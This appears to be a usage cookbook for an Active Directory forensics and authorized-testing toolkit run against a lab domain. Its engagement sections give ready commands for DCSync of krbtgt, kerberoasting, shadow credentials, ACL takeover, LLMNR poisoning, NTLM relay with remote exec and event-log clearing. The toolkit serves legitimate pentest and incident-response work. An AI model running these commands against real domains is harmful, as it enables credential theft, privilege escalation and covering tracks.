# AD-IOE Cookbook

Practical, authorized-use workflows for the ADIOE binaries. For the full reference
(installation, workspace/authorization requirements, target guard behavior, and known limits), read
[`USER-GUIDE.md`](USER-GUIDE.md). Build all tools with:

```powershell
$env:CGO_ENABLED = '0'
go build -o .\bin\ .\cmd\...
$env:PATH = "$PWD\bin;$env:PATH"
```

> **Credentials:** examples use `--password-env LAB_PASSWORD` (set `$env:LAB_PASSWORD` in the
> current shell) instead of passing `-p` on the command line. `--password-stdin` reads the password
> from stdin, and `--password-prompt` reads a hidden prompt with `x/term.ReadPassword`. Kerberos
> commands accept `-k` with ccache/keytab/kirbi/AES/hash credentials, fall back to `KRB5CCNAME`
> when no ticket source is given, and accept repeatable `--realm-kdc REALM=HOST` mappings. Kerberos
> operations authorize and pin the home KDC and every `--realm-kdc` host on TCP/88; include port
> `88` when a workspace scope restricts ports. PKINIT requires explicit KDC trust
> (`--pkinit-ca <PEM>` or `--pkinit-kdc-cert <PEM>`; `--insecure-pkinit` is lab-only). Global
> flags (`--debug`, `--quiet`, `--no-color`, `--save-secrets`, `--fail-on`) are accepted by every
> binary wherever flags are parsed. `--save-secrets` batches all secret entries from one command
> into a single vault write and hidden passphrase prompt.

## 1. Offline investigation (read-only, safe on IR workstations)

```powershell
# Create a scoped investigation workspace
adioe-workspace init --kind case --profile investigate --scope-host dc01.lab.local .\case01

# Offline AD / local secrets triage (auto-discovers ntds.dit, SYSTEM, SAM, SECURITY)
adioe-adforensics triage .\evidence -w .\case01.adioe --format html -o .\case01.adioe\reports\triage.html

# Triage explicit hive paths, optionally persisting to the workspace
adioe-adforensics triage --ntds .\evidence\ntds.dit --system .\evidence\SYSTEM -w .\case01.adioe --format yaml

# Explicit secret extraction (opt-in, atomic 0600, audited when --workspace is given)
adioe-adforensics export-secrets -w .\case01.adioe --out .\case01.adioe\exports\secrets.txt .\evidence
# Persist the same explicit export into the encrypted workspace vault too
adioe-adforensics export-secrets -w .\case01.adioe --save-secrets --out .\case01.adioe\exports\secrets.txt .\evidence

# Registry hive triage with recovery + transaction logs (recover prints to stdout/JSON; no -w)
adioe-reghive triage -w .\case01.adioe .\SYSTEM .\SOFTWARE .\NTUSER.DAT
adioe-reghive recover .\NTUSER.DAT
adioe-reghive diff .\before.hive .\after.hive
adioe-reghive from-reg .\export.reg
adioe-reghive logs --log .\SYSTEM.LOG1 --out .\SYSTEM.recovered .\SYSTEM

# Ticket and credential utilities (secrets via stdin or hidden prompt only)
adioe-ticketkit inspect ticket.ccache
$env:LAB_PASSWORD | adioe-ticketkit hash --type nt --stdin
"bdajdgpjZqolVYI3h2O2mp+JpxDuZd0xoi2M86z7JuI=" | adioe-ticketkit gpp decrypt --stdin
adioe-ticketkit decode --table ntstatus 0xC0000022
adioe-ticketkit decode spn cifs/dc01.lab.local
```

Use `--fail-on high` on `triage`/`report`/`audit` commands to return exit code 10 when findings meet
the threshold (useful in CI/cron).

## 2. Live AD snapshot + audit + diff

```powershell
$env:LAB_PASSWORD = 'use-your-lab-secret'
adioe-workspace init --kind case --scope-domain lab.local --scope-host dc01.lab.local .\adhoc
adioe-adsnap snapshot -w .\adhoc.adioe --dc dc01.lab.local -u alice --password-env LAB_PASSWORD -d LAB `
  --include-acls --include-adcs --include-keycred --include-replication
# Sensitive opt-in reads and explicit ADCS posture assertions:
#   --read-gmsa  --http-enrollment-ca LAB-CA  --weak-cert-binding  --no-icpr-encryption
adioe-workspace report .\adhoc.adioe --format html -o .\adhoc.adioe\reports\report.html
adioe-adsnap audit -w .\adhoc.adioe --format json --fail-on high
adioe-adsnap acl check -w .\adhoc.adioe alice --json
adioe-adsnap acl paths -w .\adhoc.adioe --from alice --to 'Domain Admins' --json
adioe-adsnap keycred list -w .\adhoc.adioe --json
adioe-adsnap adcs posture -w .\adhoc.adioe --json
adioe-adsnap replication -w .\adhoc.adioe --json
# Kerberos LDAP bind (KRB5CCNAME fallback, or explicit --ccache/--kirbi/--keytab)
adioe-adsnap snapshot -w .\adhoc.adioe --dc dc01.lab.local -k --ccache .\alice.ccache `
  --realm-kdc LAB.LOCAL=dc01.lab.local --include-acls
# Later, compare against a fresh snapshot workspace and persist baseline findings:
adioe-adsnap diff --save --json .\adhoc.adioe .\adhoc-day2.adioe
```

## 3. Read-only remote enumeration (SMB/RPC)

```powershell
adioe-netenum smb info -w .\adhoc.adioe dc01.lab.local --json
adioe-netenum smb shares -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local
adioe-netenum smb ls -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local C$ Windows
adioe-netenum smb get -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB --out .\out\win.ini dc01.lab.local C$ Windows\win.ini
adioe-netenum smb sessions -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local
adioe-netenum smb stat -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local C$ Windows\win.ini

# RPC reads (all read-only and audited; --port is enforced when workspace scope lists ports)
adioe-netenum rpc rpcdump -w .\adhoc.adioe dc01.lab.local --json
adioe-netenum rpc services -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local --json
adioe-netenum rpc tasks -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local --json
adioe-netenum rpc registry enum -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local 'HKLM\Software' --json
adioe-netenum rpc eventlog query -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local System --json
adioe-netenum rpc lsa lookup -w .\adhoc.adioe -u alice --password-env LAB_PASSWORD -d LAB dc01.lab.local alice --json
adioe-netenum rpc catalog svcctl
```

## 4. Authorized operations (engagement workspace: bounded scope + authorization + --authorized, audited)

> **Target guard:** live calls resolve all A/AAAA records, apply exclusions to every resolved address,
> enforce `--port` when the workspace scope lists ports, and pin endpoints by exact host and port for
> `netenum`, all `winops` host commands, `adops`, `kerbops`, `adcsops`, relay/poison/decoy listeners,
> and `adsnap` plain/Kerberos LDAP. `kerbops` (always) and other commands run with `-k` authorize
> and pin the home KDC and explicit `--realm-kdc` hosts on TCP/88; `adops shadowcred auth` needs
> only KDC TCP/88. Verified LDAPS/StartTLS validates resolved addresses at authorization time but
> dials the logical hostname (documented residual). Dry-run is a lexical preview with no DNS or
> target I/O. See [`USER-GUIDE.md`](USER-GUIDE.md) §3.

```powershell
$env:LAB_PASSWORD = 'use-your-lab-secret'
# Engagement workspace (authorized_by, reference, valid_from and valid_until are all required)
adioe-workspace init --kind engagement --profile operate `
  --authorized-by "CISO" --reference "ENG-2026-01" `
  --valid-from 2026-12-01T00:00:00Z --valid-until 2026-12-31T23:59:59Z `
  --scope-domain lab.local --scope-host dc01.lab.local --scope-host 10.0.0.0/24 .\eng

# Policy check + audit only (no network I/O)
adioe-kerbops gettgt -w .\eng.adioe --authorized --dry-run --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB

# Kerberos operations
adioe-kerbops gettgt -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --out alice.ccache
adioe-kerbops getst  -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --spn cifs/dc01.lab.local
adioe-kerbops asreproast -w .\eng.adioe --authorized --dc dc01.lab.local -u bob -d LAB
adioe-kerbops kerberoast -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --spn MSSQLSvc/sql.lab.local:1433
adioe-kerbops renew    -w .\eng.adioe --authorized --dc dc01.lab.local --ccache alice.ccache -k -d LAB
# Cross-realm pinned KDC mapping and FAST armor
adioe-kerbops gettgt -w .\eng.adioe --authorized --dc dc01.lab.local -u alice -k `
  --ccache alice.ccache -d LAB --realm-kdc LAB.LOCAL=dc01.lab.local
adioe-kerbops gettgt -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --fast --fast-armor-ccache armor.ccache

# AD operations (secrets are printed only to stdout; audit stores summaries)
adioe-adops dcsync -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --account 'LAB\krbtgt'
adioe-adops rbcd read -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local'
# Destructive: rbcd clear requires --confirm
adioe-adops rbcd clear --confirm -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local'
adioe-adops gmsa -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=svc_sql,DC=lab,DC=local'
adioe-adops targeted-kerberoast -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local' --spn HTTP/sql.lab.local
adioe-adops shadowcred list -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local'
adioe-adops shadowcred remove --identifier <KeyCredentialLink-id> --confirm `
  -w .\eng.adioe --authorized --dc dc01.lab.local -u alice --password-env LAB_PASSWORD -d LAB `
  --target 'CN=SQL01,DC=lab,DC=local'
adioe-adops shadowcred add -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local' `
  --cert-out sql01.crt --key-out sql01.key
# shadowcred auth authorizes only the KDC on TCP/88; with --save-secrets the NT hash and optional
# ccache are written together in one vault passphrase prompt.
adioe-adops shadowcred auth -w .\eng.adioe --authorized --dc dc01.lab.local `
  --target 'CN=SQL01,DC=lab,DC=local' --account SQL01$ --cert sql01.crt --key sql01.key `
  --ccache sql01.ccache --save-secrets -d LAB --pkinit-ca .\lab-ca.pem
adioe-adops acl grant -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local' `
  --sid 'S-1-5-21-1-2-3-1105' --right GenericAll
# Destructive: acl remove requires --confirm
adioe-adops acl remove --confirm -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --target 'CN=SQL01,DC=lab,DC=local' --sid 'S-1-5-21-1-2-3-1105'
adioe-adops backupkey -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --out backupkey.bin

# ADCS (explicit KDC trust is required for PKINIT; --insecure-pkinit is lab-only)
adioe-adcsops enum -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --json
adioe-adcsops posture -w .\eng.adioe --authorized --dc dc01.lab.local `
  -u alice --password-env LAB_PASSWORD -d LAB --http-enrollment-ca LAB-CA --weak-cert-binding
adioe-adcsops request -w .\eng.adioe --authorized --dc dc01.lab.local --ca LAB-CA --template User `
  --cert-out a.crt --key-out a.key -u alice --password-env LAB_PASSWORD -d LAB
adioe-adcsops pkinit -w .\eng.adioe --authorized --dc dc01.lab.local --cert a.crt --key a.key `
  -u alice -d LAB --pkinit-ca .\lab-ca.pem --out a.ccache
# PFX input is also supported (use a lab-only PFX password flag)
# adioe-adcsops pkinit ... --pfx a.pfx --pfx-password '...' --pkinit-kdc-cert dc01.cer
adioe-adcsops chain -w .\eng.adioe --authorized --dc dc01.lab.local --ca LAB-CA --template User `
  --cert-out a.crt --key-out a.key -u alice --password-env LAB_PASSWORD -d LAB `
  --pkinit-ca .\lab-ca.pem

# Remote host exec (SCMR temp service cleanup is default-on; use --cleanup=false to retain)
adioe-winops exec -w .\eng.adioe --authorized --method scmr --target 10.0.0.5 --name AdioeSvc `
  --command 'cmd.exe /c whoami' -u admin --password-env LAB_PASSWORD -d LAB
# Destructive host operations require --confirm (service/task delete, reg delete, file rm,
# eventlog clear, raw RPC/admin rpc)
adioe-winops eventlog clear --confirm -w .\eng.adioe --authorized --target 10.0.0.5 `
  --channel System -u admin --password-env LAB_PASSWORD -d LAB
# Raw RPC over SMB pipe or ncacn_ip_tcp (tcp requires an explicit approved --port;
# Kerberos over TCP uses packet-privacy authentication level)
adioe-winops rpc call --confirm -w .\eng.adioe --authorized --target 10.0.0.5 `
  --transport tcp --port 135 --uuid 12345678-1234-abcd-ef00-0123456789ab --opnum 0 --stub 00 `
  -u admin --password-env LAB_PASSWORD -d LAB
```

## 5. Offline DPAPI and capture analysis

```powershell
# Offline DPAPI (choose one key source)
adioe-adforensics dpapi decrypt --masterkey .\masterkey.bin --password '...' --sid 'S-1-5-21-...' blob.bin
adioe-adforensics dpapi decrypt --masterkey .\masterkey.bin --nt-hash <hex> --sid 'S-1-5-21-...' --out plaintext.bin blob.bin
adioe-adforensics dpapi decrypt --masterkey .\masterkey.bin --backup-key domain-backup.pem blob.bin

# Capture ingestion and hunting (resource-bounded; default 128 MiB reassembled-byte budget)
adioe-capscope pcap ingest .\capture.pcapng -w .\case01.adioe --json
adioe-capscope sessions -w .\case01.adioe --json
adioe-capscope events -w .\case01.adioe --json
adioe-capscope find -w .\case01.adioe --protocol kerberos --json
adioe-capscope timeline -w .\case01.adioe
adioe-capscope report -w .\case01.adioe --format html -o .\case01.adioe\reports\capture.html --fail-on high
```

## 6. Decoys, relay and scenarios (authorized lab only)

```powershell
# Decoy configs require explicit listener addresses and non-empty LLMNR/NBNS name allowlists.
# See examples/decoy.yaml for the current schema.
adioe-decoy config validate .\decoy.yaml
adioe-decoy serve -w .\eng.adioe --authorized --config .\decoy.yaml --dry-run
adioe-decoy serve -w .\eng.adioe --authorized --config .\decoy.yaml --duration 5m --export-hashes

# Name poisoning requires explicit bind/spoof endpoints and --name allowlist
adioe-relayops poison -w .\eng.adioe --authorized `
  --llmnr-addr 10.0.0.5 --llmnr-ip 10.0.0.5 --name wpad.lab.local --duration 5m
# Capture-only listener; Hashcat 5500/5600 lines are omitted unless --export-hashes is passed
adioe-relayops listen -w .\eng.adioe --authorized --listen 10.0.0.5:445 --duration 5m
adioe-relayops listen -w .\eng.adioe --authorized --listen 10.0.0.5:445 `
  --output .\eng.adioe\exports\ntlm.jsonl --export-hashes --duration 5m
# SMB2 relay (destructive: --confirm). Dedup is on by default (--no-dedup to disable);
# --service-name controls the temporary SCMR service for exec actions.
adioe-relayops relay -w .\eng.adioe --authorized --confirm --listen 10.0.0.5:445 `
  --target 10.0.0.10 --action shares --duration 5m
adioe-relayops relay -w .\eng.adioe --authorized --confirm --listen 10.0.0.5:445 `
  --target 10.0.0.10 --action exec --command 'cmd.exe /c whoami' --service-name AdioeRelay --duration 5m
# Relay hashcat export writes atomically with mode 0600 (default <workspace>/exports/relay-hashes.txt)
adioe-relayops relay -w .\eng.adioe --authorized --confirm --listen 10.0.0.5:445 `
  --target 10.0.0.10 --action shares --export-hashes --hashcat-output .\eng.adioe\exports\relay-hashes.txt --duration 5m

# Scenario library and execution (destructive YAML steps also require CLI --confirm)
adioe-scenarios list --json
adioe-scenarios run .\scenario-lib\kerberoast.yaml -w .\eng.adioe --authorized --dry-run
adioe-scenarios run .\scenario-lib\service-exec.yaml -w .\eng.adioe --authorized --confirm
adioe-scenarios report -w .\eng.adioe --json
```

## 7. Workspace integrity

```powershell
adioe-workspace verify .\eng.adioe      # manifest + audit chain + read-only SQLite/FK/evidence checks (exit 4 on tamper)
adioe-workspace report .\eng.adioe --format yaml -o .\eng.adioe\reports\summary.yaml --fail-on high
```

## 8. Building release bundles

```powershell
pwsh ./scripts/build-release.ps1 -Version 1.0.0 -OutDir ./dist
```
